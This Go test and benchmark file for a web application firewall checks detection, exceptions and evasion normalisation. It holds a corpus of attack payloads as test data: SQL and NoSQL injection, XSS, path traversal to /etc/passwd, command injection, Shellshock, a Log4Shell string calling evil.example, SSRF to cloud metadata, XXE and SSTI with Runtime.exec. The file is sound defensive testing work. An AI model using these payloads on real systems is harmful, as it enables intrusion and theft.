	// Test JSON (+json), malformed JSON fallback, form-encoded, query string, and filtered headers.
	p, view := resolve(map[string]string{"*": `{
		"waf": "block",
		"wafExceptions": [
			{"id": "ex-json", "paths": ["/json", "/vnd-json", "/bad-json"], "params": ["allowed"]},
			{"id": "ex-form", "paths": ["/form"], "params": ["allowed"]},
			{"id": "ex-query", "paths": ["/query"], "params": ["allowed"]},
			{"id": "ex-hdr", "paths": ["/hdr"], "headers": ["X-Allowed"]}
		]
	}`}, "", "")
	if view.Invalid {
		t.Fatal("invalid policy")
	}
	ip := netip.MustParseAddr("192.0.2.20")

	// 1. application/vnd.api+json with exempted string field, non-string fields, and clean fields.
	vndBody := `{"allowed":"<script>ok</script>","count":42,"active":true,"nested":{"k":"v"}}`
	reqVnd := httptest.NewRequest("POST", "http://app.example/vnd-json", strings.NewReader(vndBody))
	reqVnd.Header.Set("Content-Type", "application/vnd.api+json; charset=utf-8")
	resVnd, _, err := p.inspectHTTPRequest("POST", "/vnd-json", ip, reqVnd)
	if err != nil || resVnd.score != 0 || len(resVnd.exceptions) != 1 || resVnd.exceptions[0] != "ex-json" {
		t.Fatalf("vnd+json exception failed: score=%d exceptions=%+v matches=%+v err=%v", resVnd.score, resVnd.exceptions, resVnd.matches, err)
	}

	// 2. Non-exempted JSON field (raw/decoded string or key) is still caught.
	badFieldBody := `{"allowed":"<script>ok</script>","evil":"\u003cscript\u003ealert(1)\u003c/script\u003e"}`
	reqBadField := httptest.NewRequest("POST", "http://app.example/json", strings.NewReader(badFieldBody))
	reqBadField.Header.Set("Content-Type", "application/json")
	resBadField, _, err := p.inspectHTTPRequest("POST", "/json", ip, reqBadField)
	if err != nil || resBadField.score == 0 {
		t.Fatalf("expected non-exempt JSON unicode-escaped field to match, got score=%d err=%v", resBadField.score, err)
	}

	// 3. Malformed JSON falls back to raw body inspection and catches attack.
	reqMalformed := httptest.NewRequest("POST", "http://app.example/bad-json", strings.NewReader(`{"allowed":"<script>alert(1)</script>"`))
	reqMalformed.Header.Set("Content-Type", "application/json")
	resMalformed, _, err := p.inspectHTTPRequest("POST", "/bad-json", ip, reqMalformed)
	if err != nil || resMalformed.score == 0 {
		t.Fatalf("expected malformed JSON to fall back to raw body match, got score=%d err=%v", resMalformed.score, err)
	}

	// 4. Form-encoded body with exempted param vs non-exempted param.
	reqFormOK := httptest.NewRequest("POST", "http://app.example/form", strings.NewReader("allowed=%3Cscript%3Eok%3C%2Fscript%3E&&name=alice"))
	reqFormOK.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	resFormOK, _, err := p.inspectHTTPRequest("POST", "/form", ip, reqFormOK)
	if err != nil || resFormOK.score != 0 || len(resFormOK.exceptions) != 1 || resFormOK.exceptions[0] != "ex-form" {
		t.Fatalf("form exception failed: score=%d exceptions=%+v matches=%+v err=%v", resFormOK.score, resFormOK.exceptions, resFormOK.matches, err)
	}
	reqFormBad := httptest.NewRequest("POST", "http://app.example/form", strings.NewReader("allowed=ok&other=union+select+1"))
	reqFormBad.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	resFormBad, _, err := p.inspectHTTPRequest("POST", "/form", ip, reqFormBad)
	if err != nil || resFormBad.score == 0 {
		t.Fatalf("expected non-exempt form param to match, got score=%d err=%v", resFormBad.score, err)
	}

	// 5. Query string with percent-encoded exempted key and empty segment.
	reqQueryOK := httptest.NewRequest("GET", "http://app.example/query?%61llowed=%3Cscript%3Eok%3C%2Fscript%3E&&page=1", nil)
	resQueryOK, _, err := p.inspectHTTPRequest("GET", "/query", ip, reqQueryOK)
	if err != nil || resQueryOK.score != 0 || len(resQueryOK.exceptions) != 1 || resQueryOK.exceptions[0] != "ex-query" {
		t.Fatalf("query exception failed: score=%d exceptions=%+v matches=%+v err=%v", resQueryOK.score, resQueryOK.exceptions, resQueryOK.matches, err)
	}

	// 6. Filtered headers exclude Cookie and Authorization and canonicalize header names.
	reqHdr := httptest.NewRequest("GET", "http://app.example/hdr", nil)
	reqHdr.Header["x-allowed"] = []string{"<script>ok</script>"}
	reqHdr.Header.Set("Authorization", "<script>ignored-in-header-filter</script>")
	resHdr, _, err := p.inspectHTTPRequest("GET", "/hdr", ip, reqHdr)
	if err != nil || resHdr.score != 0 || len(resHdr.exceptions) != 1 || resHdr.exceptions[0] != "ex-hdr" {
		t.Fatalf("header exception failed: score=%d exceptions=%+v matches=%+v err=%v", resHdr.score, resHdr.exceptions, resHdr.matches, err)
	}

	// 7. Direct lazyTargetCache verification: nothing is parsed until invoked, and each target parses at most once.
	cache := lazyTargetCache{
		query:       "allowed=1&other=2",
		body:        `{"allowed":"1","other":"2"}`,
		bodyNormLim: defaultBodyInspectBytes,
		headers:     http.Header{"Content-Type": {"application/json"}, "X-Allowed": {"val"}, "X-Other": {"val"}},
	}
	if cache.mediaParsed || cache.queryParsed || cache.bodyParsed || cache.headersParsed {
		t.Fatal("expected lazyTargetCache fields to start unparsed")
	}
	var applied []string
	re := p.rules[0].pattern
	cache.inspectQuery(re, map[string]string{"allowed": "ex-q"}, &applied)
	if !cache.queryParsed || cache.bodyParsed || cache.headersParsed || cache.mediaParsed {
		t.Fatal("expected only queryParsed after inspectQuery")
	}
	queryPtr := &cache.queryPairs[0]
	cache.inspectQuery(re, map[string]string{"allowed": "ex-q"}, &applied)
	if &cache.queryPairs[0] != queryPtr {
		t.Fatal("expected queryPairs to be reused without reparsing")
	}

	cache.inspectBody(re, map[string]string{"allowed": "ex-b"}, &applied)
	if !cache.bodyParsed || !cache.mediaParsed || cache.headersParsed {
		t.Fatal("expected bodyParsed and mediaParsed after inspectBody")
	}
	jsonPtr := &cache.jsonFields[0]
	cache.inspectBody(re, map[string]string{"allowed": "ex-b"}, &applied)
	if &cache.jsonFields[0] != jsonPtr {
		t.Fatal("expected jsonFields to be reused without reparsing")
	}

	cache.inspectHeaders(re, map[string]string{"X-Allowed": "ex-h"}, &applied)
	if !cache.headersParsed {
		t.Fatal("expected headersParsed after inspectHeaders")
	}
	hdrPtr := &cache.cachedHeaders[0]
	cache.inspectHeaders(re, map[string]string{"X-Allowed": "ex-h"}, &applied)
	if &cache.cachedHeaders[0] != hdrPtr {
		t.Fatal("expected cachedHeaders to be reused without reparsing")
	}
}

func benchmarkPolicy(b *testing.B, raw string) *policy {
	b.Helper()
	p, view := resolve(map[string]string{"*": raw}, "", "")
	if view.Invalid {
		b.Fatalf("invalid benchmark policy: %s", raw)
	}
	return p
}

func BenchmarkWAFDefaultDetect(b *testing.B) {
	p := benchmarkPolicy(b, `{}`)
	req := httptest.NewRequest("GET", "http://app.example.test/api/v1/items?page=2&sort=recent", nil)
	req.Header.Set("User-Agent", "Mozilla/5.0 (compatible; NeoscoBench/1.0)")
	req.Header.Set("Accept", "application/json")
	req.Header.Set("Accept-Language", "en-US,en;q=0.9")
	req.Header.Set("X-Request-ID", "bench-req-0001")
	req.Header.Set("Cookie", "session=opaque-token-value; theme=dark")
	ip := netip.MustParseAddr("192.0.2.10")

	b.ReportAllocs()
	b.ResetTimer()
	for b.Loop() {
		res, _, err := p.inspectHTTPRequest("GET", "/api/v1/items", ip, req)
		if err != nil || res.score != 0 {
			b.Fatalf("unexpected inspect result: score=%d err=%v", res.score, err)
		}
	}
}

func BenchmarkWAFMultiExceptionNoMatch(b *testing.B) {
	exceptions := make([]WAFException, 32)
	for i := range exceptions {
		exceptions[i] = WAFException{
			ID:      "ex-" + strconv.Itoa(i),
			Methods: []string{"POST"},
			Paths:   []string{"glob:/admin/other-" + strconv.Itoa(i) + "/*"},
			Sources: []string{"10.0.0.0/8"},
			Params:  []string{"field_" + strconv.Itoa(i)},
		}
	}
	raw, err := json.Marshal(map[string]any{
		"waf":           "detect",
		"wafExceptions": exceptions,
	})
	if err != nil {
		b.Fatal(err)
	}
	p := benchmarkPolicy(b, string(raw))
	req := httptest.NewRequest("GET", "http://app.example.test/api/v1/items?page=2&sort=recent", nil)
	req.Header.Set("User-Agent", "Mozilla/5.0 (compatible; NeoscoBench/1.0)")
	req.Header.Set("Accept", "application/json")
	ip := netip.MustParseAddr("192.0.2.10")

	b.ReportAllocs()
	b.ResetTimer()
	for b.Loop() {
		res, _, err := p.inspectHTTPRequest("GET", "/api/v1/items", ip, req)
		if err != nil || res.score != 0 {
			b.Fatalf("unexpected inspect result: score=%d err=%v", res.score, err)
		}
	}
}

func BenchmarkWAFJSONParamException(b *testing.B) {
	rawPolicy, err := json.Marshal(map[string]any{
		"waf": "block",
		"wafExceptions": []WAFException{
			{
				ID:      "editorial-json",
				Methods: []string{"POST"},
				Paths:   []string{"glob:/api/posts/*"},
				Params:  []string{"content"},
				Sources: []string{"10.0.0.0/8"},
			},
			{
				ID:      "other-route",
				Methods: []string{"PUT"},
				Paths:   []string{"/api/other"},
				RuleIDs: []string{"sql-union"},
			},
		},
	})
	if err != nil {
		b.Fatal(err)
	}
	p := benchmarkPolicy(b, string(rawPolicy))

	obj := map[string]any{
		"content": "<script>console.log('allowed editorial snippet')</script>",
		"title":   "Quarterly engineering status update",
	}
	for i := range 48 {
		obj["field_"+strconv.Itoa(i)] = strings.Repeat("benign payload text value ", 12) + strconv.Itoa(i)
	}
	bodyBytes, err := json.Marshal(obj)
	if err != nil {
		b.Fatal(err)
	}
	ip := netip.MustParseAddr("10.1.2.3")
	var reader bytes.Reader
	req := httptest.NewRequest("POST", "http://app.example.test/api/posts/42", nil)
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Accept", "application/json")
	req.ContentLength = int64(len(bodyBytes))

	b.ReportAllocs()
	b.ResetTimer()
	for b.Loop() {
		reader.Reset(bodyBytes)
		req.Body = io.NopCloser(&reader)
		res, _, err := p.inspectHTTPRequest("POST", "/api/posts/42", ip, req)
		if err != nil || res.score != 0 {
			b.Fatalf("unexpected inspect result: score=%d matches=%+v err=%v", res.score, res.matches, err)
		}
	}
}

func BenchmarkWAFFormParamException(b *testing.B) {
	rawPolicy, err := json.Marshal(map[string]any{
		"waf": "block",
		"wafExceptions": []WAFException{
			{
				ID:      "editorial-form",
				Methods: []string{"POST"},
				Paths:   []string{"/api/form"},
				Params:  []string{"content"},
			},
		},
	})
	if err != nil {
		b.Fatal(err)
	}
	p := benchmarkPolicy(b, string(rawPolicy))

	var sb strings.Builder
	sb.WriteString("content=%3Cscript%3Eok%3C%2Fscript%3E")
	for i := range 48 {
		sb.WriteString("&field_")
		sb.WriteString(strconv.Itoa(i))
		sb.WriteString("=")
		sb.WriteString(strings.Repeat("benign+form+value+", 8))
		sb.WriteString(strconv.Itoa(i))
	}
	bodyBytes := []byte(sb.String())
	ip := netip.MustParseAddr("10.1.2.3")
	var reader bytes.Reader
	req := httptest.NewRequest("POST", "http://app.example.test/api/form", nil)
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.ContentLength = int64(len(bodyBytes))

	b.ReportAllocs()
	b.ResetTimer()
	for b.Loop() {
		reader.Reset(bodyBytes)
		req.Body = io.NopCloser(&reader)
		res, _, err := p.inspectHTTPRequest("POST", "/api/form", ip, req)
		if err != nil || res.score != 0 {
			b.Fatalf("unexpected inspect result: score=%d matches=%+v err=%v", res.score, res.matches, err)
		}
	}
}

func BenchmarkWAFQueryParamException(b *testing.B) {
	rawPolicy, err := json.Marshal(map[string]any{
		"waf": "block",
		"wafExceptions": []WAFException{
			{
				ID:      "search-query",
				Methods: []string{"GET"},
				Paths:   []string{"/search"},
				Params:  []string{"q"},
			},
		},
	})
	if err != nil {
		b.Fatal(err)
	}
	p := benchmarkPolicy(b, string(rawPolicy))

	var sb strings.Builder
	sb.WriteString("q=%3Cscript%3Eok%3C%2Fscript%3E")
	for i := range 32 {
		sb.WriteString("&filter_")
		sb.WriteString(strconv.Itoa(i))
		sb.WriteString("=benign+filter+value+")
		sb.WriteString(strconv.Itoa(i))
	}
	req := httptest.NewRequest("GET", "http://app.example.test/search?"+sb.String(), nil)
	req.Header.Set("Accept", "application/json")
	ip := netip.MustParseAddr("192.0.2.10")

	b.ReportAllocs()
	b.ResetTimer()
	for b.Loop() {
		res, _, err := p.inspectHTTPRequest("GET", "/search", ip, req)
		if err != nil || res.score != 0 {
			b.Fatalf("unexpected inspect result: score=%d matches=%+v err=%v", res.score, res.matches, err)
		}
	}
}

func BenchmarkWAFHeaderException(b *testing.B) {
	rawPolicy, err := json.Marshal(map[string]any{
		"waf": "block",
		"wafExceptions": []WAFException{
			{
				ID:      "custom-header",
				Methods: []string{"GET"},
				Paths:   []string{"/page"},
				Headers: []string{"X-Editorial-Html"},
			},
		},
	})
	if err != nil {
		b.Fatal(err)
	}
	p := benchmarkPolicy(b, string(rawPolicy))

	req := httptest.NewRequest("GET", "http://app.example.test/page", nil)
	req.Header.Set("X-Editorial-Html", "<script>ok</script>")
	for i := range 24 {
		req.Header.Set("X-Custom-Meta-"+strconv.Itoa(i), "benign-header-value-"+strconv.Itoa(i))
	}
	req.Header.Set("Cookie", "session=opaque-token")
	req.Header.Set("Authorization", "Bearer opaque-token")
	ip := netip.MustParseAddr("192.0.2.10")

	b.ReportAllocs()
	b.ResetTimer()
	for b.Loop() {
		res, _, err := p.inspectHTTPRequest("GET", "/page", ip, req)
		if err != nil || res.score != 0 {
			b.Fatalf("unexpected inspect result: score=%d matches=%+v err=%v", res.score, res.matches, err)
		}
	}
}

func TestWAFDefaultAdmitCorpus(t *testing.T) {
	type sample struct {
		name        string
		method      string
		target      string
		route       string
		media       string
		body        string
		headers     http.Header
		wantRuleIDs []string
	}

	attacks := []sample{
		{name: "01-sqli-union", method: "GET", target: "/items?id=1'+UNION+SELECT+username,password+FROM+users--", route: "items", wantRuleIDs: []string{"sql-union"}},
		{name: "02-sqli-tautology", method: "POST", target: "/login", route: "login", media: "application/json", body: `{"user":"admin' OR '1'='1","pass":"x"}`, wantRuleIDs: []string{"sqli-tautology"}},
		{name: "03-sqli-time-blind", method: "GET", target: "/search?q=1'+AND+SLEEP(5)--", route: "search", wantRuleIDs: []string{"sqli-time-blind"}},
		{name: "04-sqli-comment", method: "GET", target: "/items?id=1/**/OR/**/1=1", route: "items", wantRuleIDs: []string{"sqli-tautology"}},
		{name: "05-sqli-stacked-ddl", method: "POST", target: "/api/run", route: "api/run", media: "application/json", body: `{"id":"1; DROP TABLE users;--"}`, wantRuleIDs: []string{"sqli-stacked-ddl"}},
		{name: "06-xss-script-tag", method: "GET", target: "/search?q=%3Cscript%3Ealert(1)%3C/script%3E", route: "search", wantRuleIDs: []string{"script-element"}},
		{name: "07-xss-svg-tag", method: "POST", target: "/comment", route: "comment", media: "application/json", body: `{"text":"<svg><animate onbegin=alert(1)>"}`, wantRuleIDs: []string{"xss-dangerous-tag", "xss-event-handler"}},
		{name: "08-xss-math-tag", method: "POST", target: "/comment", route: "comment", media: "application/json", body: `{"text":"<math><maction actiontype=statusline>click</maction></math>"}`, wantRuleIDs: []string{"xss-dangerous-tag"}},
		{name: "09-xss-active-uri", method: "GET", target: "/redirect?next=javascript:alert(1)", route: "redirect", wantRuleIDs: []string{"active-uri"}},
		{name: "10-lfi-traversal", method: "GET", target: "/files/../../../../etc/passwd", route: "files/../../../../etc/passwd", wantRuleIDs: []string{"parent-directory", "lfi-sensitive-files"}},
		{name: "11-lfi-stream-wrapper", method: "GET", target: "/view?page=php://filter/convert.base64-encode/resource=index.php", route: "view", wantRuleIDs: []string{"lfi-stream-wrapper"}},
		{name: "12-ssrf-internal", method: "POST", target: "/fetch", route: "fetch", media: "application/json", body: `{"url":"http://127.0.0.1:8080/admin"}`, wantRuleIDs: []string{"ssrf-loopback-link-local"}},
		{name: "13-ssrf-cloud-metadata", method: "POST", target: "/fetch", route: "fetch", media: "application/json", body: `{"url":"http://169.254.169.254/latest/meta-data/"}`, wantRuleIDs: []string{"ssrf-cloud-metadata"}},
		{name: "14-rce-cmd-chain", method: "GET", target: "/ping?host=127.0.0.1;cat+/etc/passwd", route: "ping", wantRuleIDs: []string{"rce-shell-command"}},
		{name: "15-rce-shellshock", method: "GET", target: "/", route: "", headers: http.Header{"User-Agent": {"() { :; }; /bin/bash -c 'id'"}}, wantRuleIDs: []string{"rce-shellshock"}},
		{name: "16-java-log4shell", method: "GET", target: "/api", route: "api", headers: http.Header{"X-Api-Version": {"${jndi:ldap://evil.example/a}"}}, wantRuleIDs: []string{"java-jndi-lookup"}},
		{name: "17-protocol-ssti", method: "GET", target: "/render?tpl=%3C%25%3D+7*7+%25%3E", route: "render", wantRuleIDs: []string{"protocol-ssti"}},
		{name: "18-protocol-xxe", method: "POST", target: "/xml", route: "xml", media: "application/xml", body: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>`, wantRuleIDs: []string{"protocol-xxe-entity"}},
		{name: "19-nosql-json", method: "POST", target: "/api/login", route: "api/login", media: "application/json", body: `{"username":"admin","password":{"$ne":""}}`, wantRuleIDs: []string{"sqli-nosql-operator"}},
		{name: "20-cookie-sqli", method: "GET", target: "/account", route: "account", headers: http.Header{"Cookie": {"session=abc' UNION SELECT 1,2,3--"}}, wantRuleIDs: []string{"sql-union"}},
	}

	benign := []sample{
		{name: "benign-search", method: "GET", target: "/search?q=quarterly+sales+report&page=2&sort=desc", route: "search"},
		{name: "benign-json-profile", method: "POST", target: "/api/profile", route: "api/profile", media: "application/json", body: `{"name":"Alice O'Connor","bio":"Software engineer working on union negotiations & select committees","email":"alice@example.com"}`},
		{name: "benign-form-contact", method: "POST", target: "/contact", route: "contact", media: "application/x-www-form-urlencoded", body: "name=Bob+Smith&message=Hello%2C+please+call+me+at+555-0199.+Thanks%21"},
		{name: "benign-browser-headers", method: "GET", target: "/dashboard", route: "dashboard", headers: http.Header{
			"Host":            {"localhost:8080"},
			"Referer":         {"http://localhost:3000/home"},
			"User-Agent":      {"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36"},
			"Accept":          {"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"},
			"Accept-Language": {"en-US,en;q=0.9"},
			"Accept-Encoding": {"gzip, deflate, br"},
			"Sec-Fetch-Mode":  {"navigate"},
			"Sec-Ch-Ua":       {`"Chromium";v="128", "Not;A=Brand";v="24"`},
			"Cookie":          {"theme=dark; session_id=9f8e7d6c5b4a"},
		}},
		{name: "benign-notes-json", method: "POST", target: "/api/notes", route: "api/notes", media: "application/json", body: `{"title":"Meeting Notes (2026-12-28)","body":"Discussed 2+2=4, file paths like docs/guide.md, price $100, and CSS color: #fff;"}`},
	}

	run := func(tc sample) Event {
		t.Helper()
		// Default policy: waf=detect, threshold=5, wafParanoia=1.
		e := &Engine{layers: map[string]string{}, cache: map[string]*policy{}}
		var bodyReader io.Reader
		if tc.body != "" {
			bodyReader = strings.NewReader(tc.body)
		}
		r := httptest.NewRequest(tc.method, tc.target, bodyReader)
		if tc.media != "" {
			r.Header.Set("Content-Type", tc.media)
		}
		for k, vals := range tc.headers {
			for _, v := range vals {
				r.Header.Add(k, v)
			}
		}
		w := httptest.NewRecorder()
		allowed := allowedRequest(e, w, r, "lab", "site", tc.route)
		if !allowed || w.Code != http.StatusOK {
			t.Fatalf("%s: default detect policy unexpectedly blocked request (allowed=%v status=%d)", tc.name, allowed, w.Code)
		}
		view := e.Events(state.Identity{Global: true}, "")
		if len(view.Events) != 1 {
			t.Fatalf("%s: expected 1 event, got %d", tc.name, len(view.Events))
		}
		return view.Events[0]
	}

	detected := 0
	for _, tc := range attacks {
		ev := run(tc)
		if ev.Action != "detected" || ev.Score < 5 {
			t.Errorf("missed attack %s: action=%s score=%d matches=%+v", tc.name, ev.Action, ev.Score, ev.Matches)
			continue
		}
		detected++
		for _, wantID := range tc.wantRuleIDs {
			found := false
			for _, m := range ev.Matches {
				if m.ID == wantID {
					found = true
					break
				}
			}
			if !found {
				t.Errorf("attack %s: expected rule %q in matches %+v", tc.name, wantID, ev.Matches)
			}
		}
	}
	if detected != len(attacks) {
		t.Fatalf("default policy detected %d/%d attacks, want %d/%d", detected, len(attacks), len(attacks), len(attacks))
	}

	for _, tc := range benign {
		ev := run(tc)
		if ev.Action != "allowed" || len(ev.Matches) != 0 || ev.Score != 0 {
			t.Errorf("benign false positive %s: action=%s score=%d matches=%+v", tc.name, ev.Action, ev.Score, ev.Matches)
		}
	}
}

func TestWAFNormalizationEvasionsAndLimits(t *testing.T) {
	p1, view := resolve(map[string]string{"*": `{"waf":"block","wafParanoia":1}`}, "", "")
	if view.Invalid {
		t.Fatal("paranoia 1 policy invalid")
	}
	p2, view2 := resolve(map[string]string{"*": `{"waf":"block","wafParanoia":2}`}, "", "")
	if view2.Invalid {
		t.Fatal("paranoia 2 policy invalid")
	}

	evasions := []struct {
		name       string
		path       string
		query      string
		body       string
		wantRuleID string
	}{
		{
			name:       "json-slash-escape-ssrf-metadata",
			path:       "/fetch",
			body:       `{"url":"http:\/\/169.254.169.254\/latest\/meta-data\/"}`,
			wantRuleID: "ssrf-cloud-metadata",
		},
		{
			name:       "json-slash-escape-lfi-passwd",
			path:       "/read",
			body:       `{"path":"\/etc\/passwd"}`,
			wantRuleID: "lfi-sensitive-files",
		},
		{
			name:       "json-slash-escape-lfi-stream-wrapper",
			path:       "/read",
			body:       `{"uri":"php:\/\/filter\/resource=index.php"}`,
			wantRuleID: "lfi-stream-wrapper",
		},
		{
			name:       "json-quote-escape-nosql",
			path:       "/api/query",
			body:       `{"raw":"{\"$ne\":\"\"}"}`,
			wantRuleID: "sqli-nosql-operator",
		},
		{
			name:       "html-entity-named-xss",
			path:       "/search",
			query:      "q=&lt;script&gt;alert(1)&lt;/script&gt;",
			wantRuleID: "script-element",
		},
		{
			name:       "html-entity-numeric-decimal-xss",
			path:       "/comment",
			body:       `{"text":"&#60;script&#62;alert(1)&#60;/script&#62;"}`,
			wantRuleID: "script-element",
		},
		{
			name:       "html-entity-numeric-hex-svg-event",
			path:       "/comment",
			body:       `{"text":"&#x3c;svg onload=alert(1)&#x3e;"}`,
			wantRuleID: "xss-dangerous-tag",
		},
		{
			name:       "html-entity-double-encoded-xss",
			path:       "/comment",
			body:       `{"text":"&amp;lt;script&amp;gt;alert(1)&amp;lt;/script&amp;gt;"}`,
			wantRuleID: "script-element",
		},
		{
			name:       "repeated-slash-lfi-path",
			path:       "////etc////passwd",
			wantRuleID: "lfi-sensitive-files",
		},
		{
			name:       "repeated-slash-traversal",
			path:       "/files/..///..///etc///shadow",
			wantRuleID: "parent-directory",
		},
		{
			name:       "sqli-inline-comment-tautology",
			path:       "/items",
			query:      "id=1/**/OR/**/1=1",
			wantRuleID: "sqli-tautology",
		},
		{
			name:       "sqli-inline-comment-union",
			path:       "/items",
			query:      "id=1'/*bypass*/UNION/*x*/SELECT/**/1,2--",
			wantRuleID: "sql-union",
		},
		{
			name:       "percent-encoded-sql-comment",
			path:       "/items",
			query:      "id=1%2f**%2fOR%2f**%2f1%3d1",
			wantRuleID: "sqli-tautology",
		},
	}

	for _, tc := range evasions {
		t.Run(tc.name, func(t *testing.T) {
			matches, score := p1.inspectRE2(tc.path, tc.query, tc.body, nil)
			if score < p1.Threshold {
				t.Fatalf("expected score >= %d, got %d (matches=%+v)", p1.Threshold, score, matches)
			}
			found := false
			for _, m := range matches {
				if m.ID == tc.wantRuleID {
					found = true
					break
				}
			}
			if !found {
				t.Fatalf("expected rule %q to match, got %+v", tc.wantRuleID, matches)
			}
		})
	}

	// Preserve URL schemes when collapsing repeated slashes.
	if got := normalizeInput("http://169.254.169.254//latest///meta-data/", false, 1024); got != "http://169.254.169.254/latest/meta-data/" {
		t.Fatalf("unexpected scheme-preserving slash collapse: got %q", got)
	}
	if got := normalizeInput("file:///etc////passwd", false, 1024); got != "file:///etc/passwd" {
		t.Fatalf("unexpected file:// slash collapse: got %q", got)
	}
	// Unclosed /* (such as Accept: */*) must not be folded.
	accept := "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"
	if got := normalizeInput(accept, false, 1024); got != accept {
		t.Fatalf("unclosed /* modified: got %q want %q", got, accept)
	}

	// Raw target matching must still trigger sqli-comment-probe at paranoia 2 even though norm folds /*...*/.
	matches, _ := p2.inspectRE2("/search", "q=abc'/*comment*/", "", nil)
	foundCommentProbe := false
	for _, m := range matches {
		if m.ID == "sqli-comment-probe" {
			foundCommentProbe = true
			break
		}
	}
	if !foundCommentProbe {
		t.Fatalf("expected sqli-comment-probe to match raw SQL comment at paranoia 2, got %+v", matches)
	}

	// Enforce byte limit cap on every normalization pass (no memory amplification).
	const capBytes = 64
	oversized := strings.Repeat("&acE;", 100)
	if got := normalizeInput(oversized, false, capBytes); len(got) > capBytes {
		t.Fatalf("normalizeInput exceeded limit %d: got %d bytes", capBytes, len(got))
	}
}

func TestWAFBaselineExpandedRules(t *testing.T) {
	// Verify embedded bundle compilation, schema=1, updated version, and preserved existing IDs.
	var rawBundle WAFBundle
	if err := json.Unmarshal(embeddedWAFBundleJSON, &rawBundle); err != nil {
		t.Fatalf("unmarshal embedded bundle: %v", err)
	}
	if rawBundle.Schema != 1 {
		t.Fatalf("expected schema 1, got %d", rawBundle.Schema)
	}
	b := embeddedWAFBundle()
	if b.version == "" || b.version == "2026.12.0" {
		t.Fatalf("expected updated embedded bundle version, got %q", b.version)
	}
	ruleIDs := make(map[string]bool, len(b.rules))
	for _, r := range b.rules {
		ruleIDs[r.id] = true
	}
	for _, requiredID := range []string{
		"script-element", "active-uri", "xss-event-handler", "xss-dangerous-tag", "xss-dom-sink",
		"sql-union", "sqli-tautology", "sqli-time-blind", "sqli-stacked-ddl", "sqli-schema-probe",
		"sqli-nosql-operator", "sqli-comment-probe", "sqli-strict-keywords",
		"parent-directory", "lfi-sensitive-files", "lfi-stream-wrapper",
		"rce-shell-command", "rce-command-subst", "rce-shellshock", "rce-code-eval", "strict-shell-metachars",
		"ssrf-cloud-metadata", "ssrf-loopback-link-local", "ssrf-private-network", "ssrf-internal-scheme",
		"protocol-xxe-entity", "protocol-ssti", "protocol-crlf-injection", "protocol-null-byte",
		"java-jndi-lookup", "java-ognl-spel",
	} {
		if !ruleIDs[requiredID] {
			t.Fatalf("missing expected rule ID %q in embedded bundle", requiredID)
		}
	}

	p1, _ := resolve(map[string]string{"*": `{"waf":"block","wafParanoia":1}`}, "", "")
	p2, _ := resolve(map[string]string{"*": `{"waf":"block","wafParanoia":2}`}, "", "")

	hasRule := func(matches []Match, id string) bool {
		for _, m := range matches {
			if m.ID == id {
				return true
			}
		}
		return false
	}

	// SSRF paranoia 1: loopback and link-local targets.
	for _, payload := range []string{
		`{"url":"http://127.0.0.1/admin"}`,
		`{"url":"http://localhost:8080/internal"}`,
		`{"url":"http://[::1]/metrics"}`,
		`{"url":"http://0.0.0.0:9000/"}`,
		`{"url":"http://169.254.1.10/status"}`,
	} {
		matches, _ := p1.inspectRE2("/fetch", "", payload, nil)
		if !hasRule(matches, "ssrf-loopback-link-local") {
			t.Errorf("expected ssrf-loopback-link-local to match %s, got %+v", payload, matches)
		}
	}
	// Non-matching benign domain with localhost prefix.
	if matches, _ := p1.inspectRE2("/fetch", "", `{"url":"http://localhost.example.com/ok"}`, nil); hasRule(matches, "ssrf-loopback-link-local") {
		t.Errorf("unexpected ssrf-loopback-link-local match on public domain: %+v", matches)
	}

	// SSRF paranoia 2: RFC1918 private networks (not active at paranoia 1).
	for _, payload := range []string{
		`{"url":"http://10.0.0.1/internal"}`,
		`{"url":"http://172.16.0.1:8080/api"}`,
		`{"url":"http://172.31.255.10/api"}`,
		`{"url":"http://192.168.1.1/router"}`,
	} {
		if matches, _ := p1.inspectRE2("/fetch", "", payload, nil); hasRule(matches, "ssrf-private-network") {
			t.Errorf("ssrf-private-network should not trigger at paranoia 1 for %s", payload)
		}
		if matches, _ := p2.inspectRE2("/fetch", "", payload, nil); !hasRule(matches, "ssrf-private-network") {
			t.Errorf("expected ssrf-private-network at paranoia 2 for %s, got %+v", payload, matches)
		}
	}
	for _, publicIP := range []string{
		`{"url":"http://172.15.0.1/ok"}`,
		`{"url":"http://172.32.0.1/ok"}`,
	} {
		if matches, _ := p2.inspectRE2("/fetch", "", publicIP, nil); hasRule(matches, "ssrf-private-network") {
			t.Errorf("unexpected ssrf-private-network match on non-RFC1918 IP %s: %+v", publicIP, matches)
		}
	}

	// NoSQL operators at paranoia 1 and automatic inheritance when saved wafCategories has ["sqli"].
	sqliOnly, _ := resolve(map[string]string{"*": `{"waf":"block","wafCategories":["sqli"]}`}, "", "")
	for _, op := range []string{"$ne", "$gt", "$gte", "$lt", "$lte", "$regex", "$where", "$exists"} {
		body := `{"filter":{"` + op + `":"x"}}`
		if matches, _ := sqliOnly.inspectRE2("/api/search", "", body, nil); !hasRule(matches, "sqli-nosql-operator") {
			t.Errorf("expected sqli-nosql-operator under sqli category for %s, got %+v", op, matches)
		}
	}

	// Broadened XSS event handlers beyond the original 13.
	for _, payload := range []string{
		`<div onpointerenter=alert(1)>`,
		`<details open onbeforetoggle=alert(1)>`,
		`<body onpageshow=alert(1)>`,
		`<span onmouseenter=alert(1)>`,
	} {
		if matches, _ := p1.inspectRE2("/comment", "", payload, nil); !hasRule(matches, "xss-event-handler") {
			t.Errorf("expected xss-event-handler to match %s, got %+v", payload, matches)
		}
	}

	// Extended SSTI syntaxes.
	for _, payload := range []string{
		`<%= 7*7 %>`,
		`#{7*7}`,
		`#{system('id')}`,
		`{% set x = 7*7 %}`,
		`${T(java.lang.Runtime).getRuntime().exec('id')}`,
		`${''.getClass().forName('java.lang.Runtime')}`,
	} {
		if matches, _ := p1.inspectRE2("/render", "", payload, nil); !hasRule(matches, "protocol-ssti") {
			t.Errorf("expected protocol-ssti to match %s, got %+v", payload, matches)
		}
	}
}
